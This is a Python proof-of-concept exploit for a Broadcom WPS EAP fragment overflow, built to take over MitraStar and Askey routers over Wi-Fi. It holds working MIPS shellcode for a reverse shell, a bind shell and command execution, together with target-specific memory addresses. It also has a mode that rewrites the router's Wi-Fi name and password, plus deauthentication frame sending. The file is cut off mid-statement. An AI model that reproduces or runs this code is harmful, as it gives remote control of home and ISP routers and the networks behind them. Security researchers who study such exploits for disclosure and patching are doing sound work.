#!/usr/bin/env python3
"""
WPSplinter PoC - Broadcom WPS EAP Fragment Reassembly Buffer Overflow
Target: MitraStar GPT-2541GNAC
Based on: ricardojoserf's WPSplinter PoC (https://github.com/ricardojoserf/WPSplinter)
"""

import argparse
import struct
import sys
import time
import os

try:
    from scapy.all import (
        RadioTap, Dot11, Dot11Auth, Dot11AssoReq, Dot11AssoResp,
        Dot11ProbeReq, Dot11ProbeResp, Dot11Elt, Dot11Deauth,
        LLC, SNAP, Raw, sendp, sniff, conf, AsyncSniffer, srp1,
        Dot11Beacon, EAPOL, EAP,
    )
    try:
        from scapy.all import Dot11FCS
    except ImportError:
        Dot11FCS = None
    HAS_SCAPY = True
except ImportError:
    HAS_SCAPY = False
    Dot11FCS = None
    print("[!] scapy not available - generating offline PCAP only")


def get_dot11(pkt):
    """Get the Dot11 layer, whether it's Dot11 or Dot11FCS."""
    if pkt.haslayer(Dot11):
        return pkt[Dot11]
    if Dot11FCS and pkt.haslayer(Dot11FCS):
        return pkt[Dot11FCS]
    return None


# ============================================================
# Constants
# ============================================================
EAP_CODE_REQUEST = 1
EAP_CODE_RESPONSE = 2
EAP_TYPE_IDENTITY = 1
EAP_TYPE_EXPANDED = 254
WFA_VENDOR_ID = b"\x00\x37\x2A"
WFA_VENDOR_TYPE = struct.pack(">I", 1)  # SimpleConfig
WSC_Start = 0x01
WSC_MSG = 0x04
WSC_FRAG_ACK = 0x06
WPS_FLAG_MF = 0x01
WPS_FLAG_LF = 0x02
WPS_ATTR_VERSION = 0x104A
WPS_ATTR_MSG_TYPE = 0x1022
WPS_ATTR_UUID_E = 0x1047
WPS_ATTR_MAC_ADDR = 0x1020
WPS_ATTR_ENROLLEE_NONCE = 0x101A
WPS_ATTR_PUBLIC_KEY = 0x1032
REASSEMBLY_BUF_OFFSET = 0x0814
DECLARED_LEN_OFFSET = 0x1014
TOTAL_LEN_OFFSET = 0x1018
BUFFER_SIZE = DECLARED_LEN_OFFSET - REASSEMBLY_BUF_OFFSET  # 2048

# MitraStar RCE addresses (no ASLR, non-PIE)
# Payload offsets are 2 mod 4 for MIPS lw alignment (data starts at 0x438422).
RCE_STA_ADDR      = 0x00437C00   # STA struct base
RCE_BUF_ADDR      = 0x00438414   # STA + 0x0814 (reassembly buffer start)
RCE_DATA_ADDR     = 0x00438422   # buffer + 14 (where payload[0] lands)
RCE_SC_ADDR       = 0x00438424   # Shellcode at payload[2] (4-byte aligned)
RCE_FAKE_STRUCT   = 0x00438524   # Fake struct at payload[0x102] (4-byte aligned)
RCE_FAKE_LEVEL2   = 0x00438624   # Level2 fake struct at payload[0x202] (aligned)
RCE_OVERFLOW_A0   = 34           # frag2 overflow offset for STA+0x1044 ($a0 source)
RCE_OVERFLOW_FUNC = 38           # frag2 overflow offset for STA+0x1048 (ap_eap_sm func ptr)
RCE_OVERFLOW_TICK = 42           # frag2 overflow offset for STA+0x104c (tick handler func ptr)


# ============================================================
# Target profiles
#
# RCE_* constants above are from the MitraStar GPT-2541GNAC.
# ASKEY_RTF3505VW: sta_addr from radare2 on the real binary
# (firmware ES_s00.00_g003_R3505VWSTD203_n43). Struct-relative
# offsets identical to MitraStar — same Broadcom source tree.
# ============================================================

from dataclasses import dataclass, field
from typing import Optional, List


@dataclass
class WPSTarget:
    key: str
    name: str
    arch: Optional[str]              # "mips32be" — shellcode is MIPS32 BE only
    binary_path: Optional[str]       # daemon path on device
    sta_addr: Optional[int]          # STA struct base in .bss
    buf_rel_off: int = REASSEMBLY_BUF_OFFSET
    data_header_skip: int = 14
    sc_payload_off: int = 2
    fake_struct_payload_off: int = 0x102
    fake_level2_payload_off: int = 0x202
    level2_ptr_rel_off: int = 0x10   # fake_struct + this → pointer to fake_level2
    zero_field_rel_off: int = 4      # fake_struct + this → zeroed field
    type_field_payload_off: int = 0x3CA
    type_field_val: int = 5
    frag1_size: int = 1024
    frag2_size: int = 1450
    overflow_a0_off: int = RCE_OVERFLOW_A0
    overflow_func_off: int = RCE_OVERFLOW_FUNC
    overflow_tick_off: int = RCE_OVERFLOW_TICK
    zero_fill_offsets: List[int] = field(
        default_factory=lambda: [0, 4, 8, 10, 14, 18, 22, 26, 30])
    notes: str = ""

    @property
    def buf_addr(self) -> Optional[int]:
        return None if self.sta_addr is None else self.sta_addr + self.buf_rel_off

    @property
    def data_addr(self) -> Optional[int]:
        b = self.buf_addr
        return None if b is None else b + self.data_header_skip

    @property
    def sc_addr(self) -> Optional[int]:
        d = self.data_addr
        return None if d is None else d + self.sc_payload_off

    @property
    def fake_struct_addr(self) -> Optional[int]:
        d = self.data_addr
        return None if d is None else d + self.fake_struct_payload_off

    @property
    def fake_level2_addr(self) -> Optional[int]:
        d = self.data_addr
        return None if d is None else d + self.fake_level2_payload_off

    @property
    def max_shellcode_len(self) -> int:
        return self.fake_struct_payload_off - self.sc_payload_off

    def missing_for_rce(self) -> List[str]:
        """Fields needed for --mode rce. Non-empty → exploit will crash the daemon."""
        missing = []
        if self.arch is None:
            missing.append("arch (confirm via `file`/`readelf -h` on the real binary)")
        if self.sta_addr is None:
            missing.append("sta_addr (STA/eap_sm struct base -- see recon/recipe.md)")
        if self.binary_path is None:
            missing.append("binary_path (confirm the daemon's exact name/path on the device)")
        return missing


MITRASTAR_GPT2541GNAC = WPSTarget(
    key="mitrastar_gpt2541gnac",
    name="MitraStar GPT-2541GNAC (as tested by this tool's author, factory reset)",
    arch="mips32be",
    binary_path="wps_monitor",
    sta_addr=RCE_STA_ADDR,
    notes="Confirmed via disassembly + crash analysis. The only verified profile.",
)

ASKEY_RTF3505VW = WPSTarget(
    key="askey_rtf3505vw",
    name="Askey RTF3505VW / Movistar GPON HGU (build ES_s00.00_g003_R3505VWSTD203_n43)",
    arch="mips32be",
    binary_path="/bin/wps_monitor",
    sta_addr=0x004378B0,  # ap_eap_sm_init: lui+addiu → 0x430000+0x78b0; .bss RWX
    notes="Confirmed via r2 on real binary. Struct-relative offsets match MitraStar.",
)

TARGETS = {t.key: t for t in (MITRASTAR_GPT2541GNAC, ASKEY_RTF3505VW)}


SHELLCODE_CREATEFILE = bytes.fromhex(
    "27bdffc0"  # addiu $sp, $sp, -64
    "3c082f74"  # lui $t0, 0x2f74   "/t"
    "35086d70"  # ori $t0, 0x6d70   "mp"
    "afa80000"  # sw $t0, 0($sp)
    "3c082f77"  # lui $t0, 0x2f77   "/w"
    "35087073"  # ori $t0, 0x7073   "ps"
    "afa80004"  # sw $t0, 4($sp)
    "3c087077"  # lui $t0, 0x7077   "pw"
    "35086e00"  # ori $t0, 0x6e00   "n\0"
    "afa80008"  # sw $t0, 8($sp)
    "03a02025"  # move $a0, $sp     → "/tmp/wpspwn"
    "3c050000"  # lui $a1, 0
    "34a50301"  # ori $a1, 0x0301   O_WRONLY|O_CREAT|O_TRUNC (MIPS)
    "3c060000"  # lui $a2, 0
    "34c601a4"  # ori $a2, 0x01a4   0644
    "3c020000"  # lui $v0, 0
    "34420fa5"  # ori $v0, 4005     __NR_open
    "0000000c"  # syscall
    "00408025"  # move $s0, $v0     save fd
    "3c085243"  # lui $t0, 0x5243   "RC"
    "35084520"  # ori $t0, 0x4520   "E "
    "afa80010"  # sw $t0, 16($sp)
    "3c085750"  # lui $t0, 0x5750   "WP"
    "35085370"  # ori $t0, 0x5370   "Sp"
    "afa80014"  # sw $t0, 20($sp)
    "3c086c69"  # lui $t0, 0x6c69   "li"
    "35086e74"  # ori $t0, 0x6e74   "nt"
    "afa80018"  # sw $t0, 24($sp)
    "3c086572"  # lui $t0, 0x6572   "er"
    "35080a00"  # ori $t0, 0x0a00   "\n\0"
    "afa8001c"  # sw $t0, 28($sp)
    "02002025"  # move $a0, $s0
    "27a50010"  # addiu $a1, $sp, 16
    "3c060000"  # lui $a2, 0
    "34c60011"  # ori $a2, 17       len
    "3c020000"  # lui $v0, 0
    "34420fa4"  # ori $v0, 4004     __NR_write
    "0000000c"  # syscall
    "02002025"  # move $a0, $s0
    "3c020000"  # lui $v0, 0
    "34420fa6"  # ori $v0, 4006     __NR_close
    "0000000c"  # syscall
    "00002025"  # move $a0, $zero
    "3c020000"  # lui $v0, 0
    "34420fa1"  # ori $v0, 4001     __NR_exit
    "0000000c"  # syscall
)


def build_revshell_shellcode(ip_str, port):
    """MIPS32-BE reverse shell: connect(ip:port) → fork → dup2 → execve(/bin/sh).
    Parent exits, child gets the shell."""
    parts = [int(x) for x in ip_str.split('.')]
    ip_hi = (parts[0] << 8) | parts[1]
    ip_lo = (parts[2] << 8) | parts[3]
    P = lambda x: struct.pack(">I", x)
    sc = b""
    sc += P(0x27BDFFC0)  # addiu $sp, $sp, -64
    # socket(AF_INET=2, SOCK_STREAM=2, 0) → fd in $v0
    sc += P(0x24040002)  # addiu $a0, $zero, 2
    sc += P(0x24050002)  # addiu $a1, $zero, 2
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24021057)  # addiu $v0, $zero, 4183
    sc += P(0x0000000C)  # syscall
    sc += P(0x00408025)  # move  $s0, $v0 (save fd)
    # sockaddr_in {AF_INET, port, ip} on stack
    sc += P(0x3C080002)  # lui  $t0, 0x0002
    sc += P(0x35080000 | (port & 0xFFFF))
    sc += P(0xAFA80000)  # sw   $t0, 0($sp)
    sc += P(0x3C080000 | (ip_hi & 0xFFFF))
    sc += P(0x35080000 | (ip_lo & 0xFFFF))
    sc += P(0xAFA80004)  # sw   $t0, 4($sp)
    sc += P(0xAFA00008)  # sw   $zero, 8($sp)
    sc += P(0xAFA0000C)  # sw   $zero, 12($sp)
    # connect(fd, &addr, 16)
    sc += P(0x02002025)  # move $a0, $s0
    sc += P(0x03A02825)  # move $a1, $sp
    sc += P(0x24060010)  # addiu $a2, $zero, 16
    sc += P(0x2402104A)  # addiu $v0, $zero, 4170
    sc += P(0x0000000C)  # syscall
    # fork() — child continues, parent exits
    sc += P(0x24020FA2)  # addiu $v0, $zero, 4002 (__NR_fork)
    sc += P(0x0000000C)  # syscall
    # bnez offset: 26 child instrs + 1 for delay-slot bias
    child_code_len = 27
    sc += P(0x14400000 | (child_code_len & 0xFFFF))  # bne $v0, $zero, parent_exit
    sc += P(0x00000000)  # nop (delay slot)
    # === CHILD: dup2 → execve ===
    # dup2(fd, 0) dup2(fd, 1) dup2(fd, 2)
    for fd_num in (0, 1, 2):
        sc += P(0x02002025)  # move $a0, $s0
        sc += P(0x24050000 | fd_num)
        sc += P(0x24020FDF)  # addiu $v0, $zero, 4063
        sc += P(0x0000000C)  # syscall
    # execve("/bin/sh", ["/bin/sh", NULL], NULL)
    sc += P(0x3C082F62)  # lui  $t0, 0x2F62  "/b"
    sc += P(0x3508696E)  # ori  $t0, 0x696E  "in"
    sc += P(0xAFA80010)  # sw   $t0, 16($sp)
    sc += P(0x3C082F73)  # lui  $t0, 0x2F73  "/s"
    sc += P(0x35086800)  # ori  $t0, 0x6800  "h\0"
    sc += P(0xAFA80014)  # sw   $t0, 20($sp)
    sc += P(0x27A80010)  # addiu $t0, $sp, 16
    sc += P(0xAFA80018)  # sw   $t0, 24($sp) argv[0]
    sc += P(0xAFA0001C)  # sw   $zero, 28($sp) NULL
    sc += P(0x27A40010)  # addiu $a0, $sp, 16
    sc += P(0x27A50018)  # addiu $a1, $sp, 24
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24020FAB)  # addiu $v0, $zero, 4011
    sc += P(0x0000000C)  # syscall
    # === PARENT EXIT ===
    sc += P(0x00002025)  # move  $a0, $zero
    sc += P(0x24020FA1)  # addiu $v0, $zero, 4001 (__NR_exit)
    sc += P(0x0000000C)  # syscall
    return sc


def build_bindshell_shellcode(port):
    """MIPS32-BE bind shell: socket → bind(port) → listen → fork → accept → dup2 → execve.
    Parent exits, child gets the shell."""
    P = lambda x: struct.pack(">I", x)
    sc = b""
    sc += P(0x27BDFFC0)  # addiu $sp, $sp, -64
    # socket(AF_INET=2, SOCK_STREAM=2, 0)
    sc += P(0x24040002)  # addiu $a0, $zero, 2
    sc += P(0x24050002)  # addiu $a1, $zero, 2
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24021057)  # addiu $v0, $zero, 4183
    sc += P(0x0000000C)  # syscall
    sc += P(0x00408025)  # move  $s0, $v0 (server fd)
    # sockaddr_in {AF_INET, port, 0.0.0.0}
    sc += P(0x3C080002)  # lui   $t0, 0x0002
    sc += P(0x35080000 | (port & 0xFFFF))  # ori $t0, port
    sc += P(0xAFA80000)  # sw    $t0, 0($sp)
    sc += P(0xAFA00004)  # sw    $zero, 4($sp) INADDR_ANY
    sc += P(0xAFA00008)  # sw    $zero, 8($sp)
    sc += P(0xAFA0000C)  # sw    $zero, 12($sp)
    # bind(fd, &addr, 16)
    sc += P(0x02002025)  # move  $a0, $s0
    sc += P(0x03A02825)  # move  $a1, $sp
    sc += P(0x24060010)  # addiu $a2, $zero, 16
    sc += P(0x24021049)  # addiu $v0, $zero, 4169
    sc += P(0x0000000C)  # syscall
    # listen(fd, 1)
    sc += P(0x02002025)  # move  $a0, $s0
    sc += P(0x24050001)  # addiu $a1, $zero, 1
    sc += P(0x2402104E)  # addiu $v0, $zero, 4174
    sc += P(0x0000000C)  # syscall
    # fork() — child=0 continues to accept, parent exits
    sc += P(0x24020FA2)  # addiu $v0, $zero, 4002 (__NR_fork)
    sc += P(0x0000000C)  # syscall
    # child: $v0=0, parent: $v0=child_pid (>0)
    # bnez offset: 32 child instrs + 1 for delay-slot bias
    child_code_len = 33
    sc += P(0x14400000 | (child_code_len & 0xFFFF))  # bne $v0, $zero, parent_exit
    sc += P(0x00000000)  # nop (delay slot)
    # === CHILD: accept → dup2 → execve ===
    # accept(fd, NULL, NULL)
    sc += P(0x02002025)  # move  $a0, $s0
    sc += P(0x00002825)  # move  $a1, $zero
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24021048)  # addiu $v0, $zero, 4168
    sc += P(0x0000000C)  # syscall
    sc += P(0x00408825)  # move  $s1, $v0 (client fd)
    # dup2(client_fd, 0/1/2)
    for fd_num in (0, 1, 2):
        sc += P(0x02202025)  # move  $a0, $s1
        sc += P(0x24050000 | fd_num)  # addiu $a1, $zero, fd_num
        sc += P(0x24020FDF)  # addiu $v0, $zero, 4063
        sc += P(0x0000000C)  # syscall
    # execve("/bin/sh", ["/bin/sh", NULL], NULL)
    sc += P(0x3C082F62)  # lui   $t0, 0x2F62 "/b"
    sc += P(0x3508696E)  # ori   $t0, 0x696E "in"
    sc += P(0xAFA80010)  # sw    $t0, 16($sp)
    sc += P(0x3C082F73)  # lui   $t0, 0x2F73 "/s"
    sc += P(0x35086800)  # ori   $t0, 0x6800 "h\0"
    sc += P(0xAFA80014)  # sw    $t0, 20($sp)
    sc += P(0x27A80010)  # addiu $t0, $sp, 16
    sc += P(0xAFA80018)  # sw    $t0, 24($sp) argv[0]
    sc += P(0xAFA0001C)  # sw    $zero, 28($sp) NULL
    sc += P(0x27A40010)  # addiu $a0, $sp, 16
    sc += P(0x27A50018)  # addiu $a1, $sp, 24
    sc += P(0x00003025)  # move  $a2, $zero
    sc += P(0x24020FAB)  # addiu $v0, $zero, 4011
    sc += P(0x0000000C)  # syscall
    # === PARENT EXIT ===
    sc += P(0x00002025)  # move  $a0, $zero
    sc += P(0x24020FA1)  # addiu $v0, $zero, 4001 (__NR_exit)
    sc += P(0x0000000C)  # syscall
    return sc


def build_pwn_command(ssid, psk):
    """Build the nvram command for --pwn. nvram commit alone re-applies SSID+PSK
    live (Broadcom radio hook). Do NOT kill nas — breaks WPA until reboot."""
    L = "/lib:/lib/private:/usr/lib"
    return (
        "export LD_LIBRARY_PATH=" + L + ";"
        "nvram set wl0_ssid=" + ssid + ";"
        "nvram set wl0_wpa_psk=" + psk + ";"
        "nvram commit"
    )


def build_cmd_exec_shellcode(target, cmd, aux_payload_off=0x206):
    """MIPS32-BE execve("/bin/sh","-c",cmd). argv embedded at fixed .bss address.
    Returns (shellcode, aux_blob, aux_payload_off)."""
    base = target.data_addr + aux_payload_off
    blob = bytearray()

    def put(b):
        off = len(blob)
        blob.extend(b)
        return off

    off_binsh = put(b"/bin/sh\x00")
    off_dashc = put(b"-c\x00")
    off_cmd = put(cmd.encode() + b"\x00")
    while len(blob) % 4:
        blob.append(0)
    off_argv = len(blob)
    a_binsh = base + off_binsh
    a_dashc = base + off_dashc
    a_cmd = base + off_cmd
    blob += struct.pack(">IIII", a_binsh, a_dashc, a_cmd, 0)
    a_argv = base + off_argv

    def LI(rt, val, rs=None):  # lui rt,hi ; ori rt,rs,lo
        rs = rt if rs is None else rs
        return struct.pack(
            ">II",
            0x3C000000 | (rt << 16) | ((val >> 16) & 0xFFFF),
            0x34000000 | (rs << 21) | (rt << 16) | (val & 0xFFFF),
        )

    sc = b""
    sc += LI(4, a_binsh)                  # a0 = "/bin/sh"
    sc += LI(5, a_argv)                   # a1 = argv
    sc += struct.pack(">I", 0x00003025)   # move  $a2, $zero   (envp = NULL)
    sc += struct.pack(">I", 0x24020FAB)   # addiu $v0, $zero, 4011 (__NR_execve)
    sc += struct.pack(">I", 0x0000000C)   # syscall
    return sc, bytes(blob), aux_payload_off


def build_pwn_bindshell_shellcode(target, cmd, port, aux_payload_off=0x206):
    """Combined --pwn + bind shell. alarm(0) → socket → bind → listen → fork.
    Child: nvram change + exit. Parent: accept → dup2 → shell.
    Returns (shellcode, aux_blob, aux_payload_off)."""
    P = lambda x: struct.pack(">I", x)
    base = target.data_addr + aux_payload_off
    blob = bytearray()

    def put(b):
        o = len(blob)
        blob.extend(b)
        return o

    o_binsh = put(b"/bin/sh\x00")
    o_dashc = put(b"-c\x00")
    o_cmd = put(cmd.encode() + b"\x00")
    while len(blob) % 4:
        blob.append(0)
    a_binsh = base + o_binsh
    a_dashc = base + o_dashc
    a_cmd = base + o_cmd
    o_argv_nv = len(blob)
    blob += struct.pack(">IIII", a_binsh, a_dashc, a_cmd, 0)   # ["/bin/sh","-c",cmd,0]
    o_argv_sh = len(blob)
    blob += struct.pack(">II", a_binsh, 0)                     # ["/bin/sh",0]
    a_argv_nv = base + o_argv_nv
    a_argv_sh = base + o_argv_sh

    def LI(rt, val, rs=None):
        rs = rt if rs is None else rs
        return P(0x3C000000 | (rt << 16) | ((val >> 16) & 0xFFFF)) + \
               P(0x34000000 | (rs << 21) | (rt << 16) | (val & 0xFFFF))

    # socket(AF_INET,SOCK_STREAM,0); bind(port); listen; alarm(0); fork
    head = b""
    head += P(0x27BDFFC0)                                      # addiu sp,sp,-0x40
    head += P(0x24040002) + P(0x24050002) + P(0x00003025)      # a0=2,a1=2,a2=0
    head += P(0x24021057) + P(0x0000000C) + P(0x00408025)      # socket();  move s0,v0
    head += P(0x3C080002) + P(0x35080000 | (port & 0xFFFF)) + P(0xAFA80000)  # sin_family+port
    head += P(0xAFA00004) + P(0xAFA00008) + P(0xAFA0000C)      # INADDR_ANY + pad
    head += P(0x02002025) + P(0x03A02825) + P(0x24060010) + P(0x24021049) + P(0x0000000C)  # bind(s0,sp,16)
    head += P(0x02002025) + P(0x24050001) + P(0x2402104E) + P(0x0000000C)   # listen(s0,1)
    head += P(0x00002025) + P(0x24020FBB) + P(0x0000000C)      # alarm(0): cancel wps_monitor timers
    head += P(0x24020FA2) + P(0x0000000C)                      # fork()

    # child (v0==0): run nvram command to change Wi-Fi, then exit
    child = b""
    child += LI(4, a_binsh) + LI(5, a_argv_nv) + P(0x00003025) # a0="/bin/sh", a1=argv_nv, a2=0
    child += P(0x24020FAB) + P(0x0000000C)                     # execve("/bin/sh",["-c",cmd],0)
    child += P(0x00002025) + P(0x24020FA1) + P(0x0000000C)     # exit(0) if execve fails

    # parent (v0!=0): accept -> dup2 -> interactive shell
    parent = b""
    parent += P(0x02002025) + P(0x00002825) + P(0x00003025) + P(0x24021048) + P(0x0000000C)  # accept(s0,0,0)
    parent += P(0x00408825)                                     # move s1,v0 (client fd)
    for n in (0, 1, 2):
        parent += P(0x02202025) + P(0x24050000 | n) + P(0x24020FDF) + P(0x0000000C)  # dup2(s1,n)
    parent += LI(4, a_binsh) + LI(5, a_argv_sh) + P(0x00003025)
    parent += P(0x24020FAB) + P(0x0000000C)                     # execve(/bin/sh,[/bin/sh,0],0)

    # bnez v0 (parent) skips over delay slot + child to parent block
    child_words = len(child) // 4
    bnez = P(0x14400000 | ((child_words + 1) & 0xFFFF))
    sc = head + bnez + P(0x00000000) + child + parent
    return sc, bytes(blob), aux_payload_off


# ============================================================
# EAP-WSC Frame builders
# ============================================================

def build_wps_tlv(attr_type, value):
    return struct.pack(">HH", attr_type, len(value)) + value


def build_eap_wsc_fragment(identifier, opcode, flags, payload,
                           declared_length=None):
    wsc = WFA_VENDOR_ID + WFA_VENDOR_TYPE
    wsc += bytes([opcode, flags])
    if flags & WPS_FLAG_LF and declared_length is not None:
        wsc += struct.pack(">H", declared_length)
    wsc += payload
    eap_len = 5 + len(wsc)
    eap = struct.pack(">BBH", EAP_CODE_RESPONSE, identifier, eap_len)
    eap += bytes([EAP_TYPE_EXPANDED])
    eap += wsc
    return eap


def build_eapol_frame(eap_data):
    return struct.pack(">BBH", 1, 0, len(eap_data)) + eap_data


def build_802_11_data(src, dst, bssid, eapol_data):
    if not HAS_SCAPY:
        return None
    return RadioTap() / \
        Dot11(type=2, subtype=0, addr1=dst, addr2=src, addr3=bssid,
              FCfield="to_DS") / \
        LLC(dsap=0xaa, ssap=0xaa, ctrl=3) / \
        SNAP(OUI=0, code=0x888e) / \
        Raw(load=eapol_data)


def parse_eap_from_frame(pkt):
    """Extract EAP fields from a sniffed 802.11 data frame."""
    # Method 1: Scapy parsed EAPOL/EAP natively
    if pkt.haslayer(EAPOL):
        eapol = pkt[EAPOL]
        if eapol.type == 0 and pkt.haslayer(EAP):
            eap = pkt[EAP]
            eap_type = getattr(eap, 'type', None)
            wsc_opcode = None
            eap_raw = bytes(eap)
            if eap_type == EAP_TYPE_EXPANDED and len(eap_raw) >= 13:
                # EAP header(5) + VendorId(3) + VendorType(4) + OpCode(1)
                wsc_opcode = eap_raw[12]
            return {
                "code": eap.code, "id": eap.id, "length": eap.len,
                "type": eap_type, "wsc_opcode": wsc_opcode,
                "raw": eap_raw,
            }
    # Method 2: Fallback to Raw layer parsing
    if pkt.haslayer(Raw):
        raw = bytes(pkt[Raw])
        if len(raw) >= 4:
            eapol_ver, eapol_type, eapol_len = struct.unpack(">BBH", raw[:4])
            if eapol_type == 0 and len(raw) >= 4 + 4:
                eap_data = raw[4:]
                code, eid, elen = struct.unpack(">BBH", eap_data[:4])
                eap_type = eap_data[4] if len(eap_data) > 4 else None
                wsc_opcode = None
                if eap_type == EAP_TYPE_EXPANDED and len(eap_data) >= 13:
                    wsc_opcode = eap_data[12]
                return {
                    "code": code, "id": eid, "length": elen,
                    "type": eap_type, "wsc_opcode": wsc_opcode,
                    "raw": eap_data,
                }
    return None


# ============================================================
# WPSplinter Exploit
# ============================================================

class WPSplinterExploit:
    def __init__(self, interface, target_bssid=None, target_ssid=None,
                 channel=None, src_mac=None, mode="check", verbose=True,
                 shellcode=None, target="mitrastar_gpt2541gnac",
                 aux_blob=None, aux_payload_off=0x206):
        self.interface = interface
        self.target_bssid = target_bssid
        self.target_ssid = target_ssid
        self.channel = channel
        self.src_mac = src_mac or self._random_mac()
        self.mode = mode
        self.verbose = verbose
        self.shellcode = shellcode or SHELLCODE_CREATEFILE
        self.aux_blob = aux_blob            # extra data embedded in frag1 (e.g. --pwn cmd)
        self.aux_payload_off = aux_payload_off
        self.eap_id = 1
        self.pcap_frames = []
        self.target = TARGETS[target] if isinstance(target, str) else target

    def scan_for_target(self, ssid=None):
        """Scan channels 1-13 for target AP by BSSID or SSID.
        Returns (bssid, channel, essid) or (None, None, None)."""
        if not HAS_SCAPY:
            return None, None, None
        target_bssid = self.target_bssid.lower() if self.target_bssid else None
        result = {"bssid": None, "channel": None, "essid": None}

        def _beacon_handler(pkt):
            if result["channel"]:
                return
            if not pkt.haslayer(Dot11Beacon):
                return
            d = get_dot11(pkt)
            if d is None or not d.addr2:
                return
            bssid = d.addr2.lower()
            elt = pkt.getlayer(Dot11Elt)
            essid = None
            ch = None
            while elt:
                if elt.ID == 0:
                    essid = elt.info.decode(errors='ignore')
                if elt.ID == 3 and len(elt.info) >= 1:
                    ch = elt.info[0]
                elt = elt.payload.getlayer(Dot11Elt)
            if ch is None:
                return
            if target_bssid and bssid == target_bssid:
                result["bssid"] = bssid
                result["channel"] = ch
                result["essid"] = essid
            elif ssid and essid == ssid:
                result["bssid"] = bssid
                result["channel"] = ch
                result["essid"] = essid

        for dwell in (0.3, 1.0):
            for ch in range(1, 14):
                os.system(f"iw dev {self.interface} set channel {ch} 2>/dev/null")
                sniff(iface=self.interface, timeout=dwell,
                      lfilter=lambda p: p.haslayer(Dot11Beacon),
                      prn=_beacon_handler, store=0)
                if result["channel"]:
                    return result["bssid"], result["channel"], result["essid"]

        return None, None, None

    def scan_all_networks(self, scan_time=2):
        """Scan channels 1-13 and collect all APs with ESSID/crypto/WPS info."""
        if not HAS_SCAPY:
            return []
        aps = {}

        def _beacon_handler(pkt):
            if not pkt.haslayer(Dot11Beacon):
                return
            d = get_dot11(pkt)
            if d is None or not d.addr2:
                return
            bssid = d.addr2.upper()
            if bssid in aps:
                return
            essid = ""
            wps = False
            crypto = set()
            ch = None
            elt = pkt[Dot11Elt] if pkt.haslayer(Dot11Elt) else None
            while elt:
                if elt.ID == 0:
                    try:
                        essid = elt.info.decode("utf-8", errors="replace")
                    except Exception:
                        essid = elt.info.hex()
                elif elt.ID == 3 and elt.info:
                    ch = elt.info[0]
                elif elt.ID == 48:
                    crypto.add("WPA2")
                elif elt.ID == 221:
                    info = bytes(elt.info) if elt.info else b""
                    if info[:4] == b"\x00\x50\xf2\x01":
                        crypto.add("WPA")
                    if info[:4] == b"\x00\x50\xf2\x04":
                        wps = True
                elt = elt.payload if elt.payload and isinstance(elt.payload, Dot11Elt) else None
            aps[bssid] = {
                "essid": essid or "<hidden>",
                "bssid": bssid,
                "channel": ch or 0,
                "wps": wps,
                "crypto": "/".join(sorted(crypto)) or "Open",
            }

        print(f"[*] Scanning WiFi networks on {self.interface} ...")
        for ch in range(1, 14):
            os.system(f"iw dev {self.interface} set channel {ch} 2>/dev/null")
            sniff(iface=self.interface, timeout=scan_time,
                  prn=_beacon_handler, store=0)
            #sys.stdout.write(
            #    f"\r    Channel {ch}/13 - {len(aps)} APs found")
            #sys.stdout.flush()
        #print()
        return list(aps.values())

    def set_channel(self, channel):
        self.channel = channel
        os.system(f"iw dev {self.interface} set channel {channel}")

    def _send_deauth(self):
        if not HAS_SCAPY or not self.target_bssid:
            return
        deauth = RadioTap() / \
            Dot11(type=0, subtype=12, addr1=self.target_bssid,
                  addr2=self.src_mac, addr3=self.target_bssid) / \
            Dot11Deauth(reason=3)
        for _ in range(3):
            sendp(deauth, iface=self.interface, verbose=0)
            time.sleep(0.05)

    def _random_mac(self):
        import random
        mac = [0x02, 0x00] + [random.randint(0, 255) for _ in range(4)]
        return ":".join(f"{b:02x}" for b in mac)

    def log(self, msg):
        if self.verbose:
            print(f"[*] {msg}")

    def _send_and_wait(self, pkt, match_filter=None, retries=5, timeout=1.0,
                        resend_gap=0.05):
        """Send pkt and wait for a matching reply, retrying up to `retries` times.
        Uses srp1() (single socket) — AsyncSniffer+sendp silently drops replies
        on rtw88_8814au due to concurrent AF_PACKET sockets on the same interface."""
        for _ in range(retries):
            reply = srp1(pkt, iface=self.interface, timeout=timeout,
                         verbose=0)
            if reply is not None and (match_filter is None
                                       or match_filter(reply)):
                return reply
            time.sleep(resend_gap)
        return None

    def _build_rce_frag1(self, size):
        """Build fragment 1 payload: shellcode + fake structs at target offsets."""
        t = self.target
        payload = bytearray(size)
        sc = self.shellcode
        max_len = t.max_shellcode_len
        if len(sc) > max_len:
            self.log(f"WARNING: Shellcode {len(sc)}B truncated to {max_len}B")
            sc = sc[:max_len]
        payload[t.sc_payload_off:t.sc_payload_off + len(sc)] = sc

        # Optional aux blob (--pwn: /bin/sh argv strings referenced by the
        # cmd-exec shellcode). Sits in the free window after the fake structs,
        # before the mode field -- caller validates it fits.
        if self.aux_blob:
            ao = self.aux_payload_off
            payload[ao:ao + len(self.aux_blob)] = self.aux_blob

        struct.pack_into(">I", payload,
                          t.fake_struct_payload_off + t.level2_ptr_rel_off,
                          t.fake_level2_addr)
        struct.pack_into(">I", payload,
                          t.fake_struct_payload_off + t.zero_field_rel_off,
                          0x00000000)
        struct.pack_into(">I", payload, t.type_field_payload_off,
                          t.type_field_val)
        return bytes(payload)

    def _build_wsc_m1_payload(self, size):
        payload = b""
        payload += build_wps_tlv(WPS_ATTR_VERSION, b"\x20")
        payload += build_wps_tlv(WPS_ATTR_MSG_TYPE, b"\x04")  # M1
        payload += build_wps_tlv(WPS_ATTR_UUID_E, os.urandom(16))
        mac_bytes = bytes.fromhex(self.src_mac.replace(":", ""))
        payload += build_wps_tlv(WPS_ATTR_MAC_ADDR, mac_bytes)
        payload += build_wps_tlv(WPS_ATTR_ENROLLEE_NONCE, os.urandom(16))
        remaining = size - len(payload) - 4
        if remaining > 0:
            payload += build_wps_tlv(WPS_ATTR_PUBLIC_KEY, b"\x41" * remaining)
        return payload

    def build_overflow_fragments(self, start_eap_id=2):
        """Build the two RCE overflow fragments from self.target offsets."""
        t = self.target
        fragments = []
        eap_id = start_eap_id

        frag1_payload = self._build_rce_frag1(t.frag1_size)
        frag1 = build_eap_wsc_fragment(
            identifier=eap_id, opcode=WSC_MSG,
            flags=WPS_FLAG_MF | WPS_FLAG_LF,
            payload=frag1_payload, declared_length=0xFFFF,
        )
        fragments.append((frag1,
            f"Fragment 1: MF+LF, RCE payload (shellcode+fake structs), "
